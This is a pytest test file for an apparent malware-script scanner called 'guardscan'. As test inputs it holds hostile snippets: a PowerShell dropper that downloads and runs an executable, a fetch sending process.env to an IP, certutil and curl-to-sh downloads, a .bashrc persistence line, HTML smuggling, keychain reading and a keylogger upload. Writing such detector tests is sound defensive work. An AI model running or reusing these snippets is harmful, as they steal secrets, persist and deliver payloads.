"""Script analyzers: positives with exact lines, and look-alike negatives that must stay silent."""

from __future__ import annotations

import base64
from pathlib import Path

import pytest

from guardscan.analyzers import analyzers_for, javascript, powershell, python_ast, shell
from guardscan.context import FileContext
from guardscan.models import Finding

J = "".join


def run(name: str, text: str) -> list[Finding]:
    ctx = FileContext(path=Path(name), display=name, data=text.encode())
    return [f for analyzer in analyzers_for(ctx) for f in analyzer(ctx)]


def ids(name: str, text: str) -> set[str]:
    return {f.rule_id for f in run(name, text)}


# --- Python ------------------------------------------------------------------------------------------
def test_py_taint_through_alias_and_variable() -> None:
    src = J(["from base64 import b64decode as d\n", "x = d('cHJpbnQoMSk=')\n", "y = x.decode()\n", "ex", "ec(y)\n"])
    findings = run("a.py", src)
    hit = next(f for f in findings if f.rule_id == "GS-PY-001")
    assert hit.line == 4


def test_py_chr_join_and_reversed_builtin() -> None:
    assert "GS-PY-001" in ids("a.py", J(["ev", "al(''.join(chr(c) for c in [49]))\n"]))
    assert "GS-PY-004" in ids("a.py", "import builtins\nf = getattr(builtins, 'lave'[::-1])\n")


@pytest.mark.parametrize(
    "src",
    [
        "eval('1 + 1')\n",
        "import base64\nprint(base64.b64decode('aGk='))\n",
        "exec(compile(open('setup.py').read(), 'setup.py', 'exec'))\n",
        "import importlib\nm = importlib.import_module(name)\n",
        "import builtins\ncls = getattr(builtins, err_name, ValueError)\n",
        "import keyboard\nkeyboard.add_hotkey('ctrl+q', quit)\n",
        "import socket, os\ns = socket.socket()\ns.connect(('db', 5432))\nos.dup2(1, 2)\n",
    ],
)
def test_py_benign_lookalikes(src: str) -> None:
    assert {i for i in ids("a.py", src) if i.startswith("GS-PY")} == set()


def test_py_keyhook_alone_is_low_and_with_upload_is_high() -> None:
    hook = "from pynput import keyboard\nl = keyboard.Listener(on_press=cb)\n"
    alone = run("k.py", hook)
    assert [(f.rule_id, f.severity.value) for f in alone] == [("GS-PY-012", "low")]
    combo = run("k.py", hook + "import requests\nrequests.post('https://x.example', data=buf)\n")
    assert ("GS-PY-011", "high") in {(f.rule_id, f.severity.value) for f in combo}


def test_py_syntax_error_is_info_only() -> None:
    findings = python_ast.analyze(FileContext(Path("b.py"), "b.py", b"def broken(:\n"))
    assert [f.rule_id for f in findings] == ["GS-PY-000"]


# --- PowerShell / batch ------------------------------------------------------------------------------
def test_ps_encoded_command_is_decoded_in_evidence() -> None:
    blob = base64.b64encode("Write-Output 'synthetic marker'".encode("utf-16-le")).decode()
    findings = run("x.ps1", J(["powershell -NoProfile -E", "ncodedCommand ", blob, "\n"]))
    enc = next(f for f in findings if f.rule_id == "GS-PS-001")
    assert "decoded: Write-Output 'synthetic marker'" in enc.evidence
    assert powershell.decode_encoded_command("no payload here") is None


def test_ps_benign_admin_script() -> None:
    src = "Invoke-WebRequest -Uri https://x.example/a.zip -OutFile a.zip\nExpand-Archive a.zip -DestinationPath .\n"
    assert ids("a.ps1", src) == set()


def test_batch_lolbins() -> None:
    assert "GS-BAT-002" in ids("a.bat", J(["certutil -urlcache -split -f http://h/x.exe ", "x.exe\n"]))
    assert ids("a.bat", "certutil -hashfile x.exe SHA256\n") == set()


# --- JavaScript --------------------------------------------------------------------------------------
def test_js_obfuscator_density() -> None:
    body = "".join(f"var _0x{i:04x}=_0x{i + 1:04x};" for i in range(400))
    findings = javascript.analyze(FileContext(Path("o.js"), "o.js", body.encode()))
    assert [f.rule_id for f in findings] == ["GS-JS-010"]


def test_js_lifecycle_benign() -> None:
    assert ids("package.json", '{"scripts": {"postinstall": "node scripts/build.js"}}') == set()


def test_js_env_dump_to_ip() -> None:
    src = J(["fetch('http://", "10.0.0.9/c', {method:'POST', body: JSON.stringify(process.env)})\n"])
    assert "GS-JS-008" in ids("i.js", src)


# --- shell -------------------------------------------------------------------------------------------
def test_shell_shebang_without_extension_is_analyzed() -> None:
    ctx = FileContext(Path("runme"), "runme", J(["#!/bin/bash\nbase64 -d p.b64 | ", "sh\n"]).encode())
    assert shell.wants(ctx)
    assert "GS-SH-006" in {f.rule_id for f in shell.analyze(ctx)}


def test_shell_profile_launching_temp_program_is_high() -> None:
    findings = run("p.sh", "echo '/tmp/.k &' >> ~/.bashrc\n")
    assert ("GS-SH-020", "high") in {(f.rule_id, f.severity.value) for f in findings}


def test_webhook_mask_keeps_host_hides_token() -> None:
    from guardscan.redact import mask

    masked = mask("https://discord.com/api/webhooks/123/secret-token")
    assert masked == "https://discord.com/api/webhooks/...[redacted, 16 chars]"


def test_shell_curl_pipe_https_is_low_only() -> None:
    findings = run("i.sh", J(["cu", "rl -fsSL https://get.example.com | sh\n"]))
    assert {(f.rule_id, f.severity.value) for f in findings} == {("GS-SH-001", "low")}


# --- HTML / AppleScript / VBS ------------------------------------------------------------------------
def test_html_hidden_iframe_and_smuggling() -> None:
    assert "GS-HTML-003" in ids("p.html", '<iframe width="0" height="0" src="https://x.example/a"></iframe>')
    smuggle = "<script>const b=new Blob([Uint8Array.from(atob(d))]);a.download='inv.iso';</script>"
    assert "GS-HTML-002" in ids("s.html", smuggle)


def test_applescript_keychain() -> None:
    assert "GS-OSA-004" in ids("a.applescript", 'do shell script "security find-generic-password -wa Chrome"')


def test_vbs_chr_execute() -> None:
    assert "GS-VBS-003" in ids("a.vbs", "Execute Chr(77) & Chr(115) & Chr(103)\n")


# --- secrets -----------------------------------------------------------------------------------------
def test_secrets_redacted_and_placeholders_ignored() -> None:
    key = J(["ghp_", "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"])
    findings = run("c.yml", f"token: {key}\nexample: AKIAIOSFODNN7EXAMPLE\n")
    assert [(f.rule_id, f.line) for f in findings] == [("GS-SEC-002", 1)]
    assert key not in findings[0].evidence and "redacted" in findings[0].evidence


def test_binary_files_get_no_text_analyzers() -> None:
    ctx = FileContext(Path("x.py"), "x.py", b"\x00\x01exec(base64.b64decode(x))")
    assert analyzers_for(ctx) == []


def test_ps_download_and_run_executable() -> None:
    dropper = (
        "$c = New-Object Net.WebClient\n"
        "$c.DownloadFile('http://198.51.100.7/s.bin', \"$env:TEMP\\upd.exe\")\n"
        'Start-Process "$env:TEMP\\upd.exe"\n'
    )
    assert {"GS-PS-014"} <= ids("a.ps1", dropper) | {f.rule_id for f in run("a.ps1", dropper)}
    assert max(f.severity.rank for f in run("a.ps1", dropper)) >= 3  # HIGH
    installer = (
        "Invoke-WebRequest https://download.example.com/setup.exe -OutFile setup.exe\n"
        "Start-Process .\\setup.exe -ArgumentList '/S' -Wait\n"
    )
    assert [(f.rule_id, f.severity.value) for f in run("i.ps1", installer)] == [("GS-PS-013", "medium")]
    assert ids("j.ps1", "Invoke-WebRequest https://x.example/data.json -OutFile data.json\n") == set()
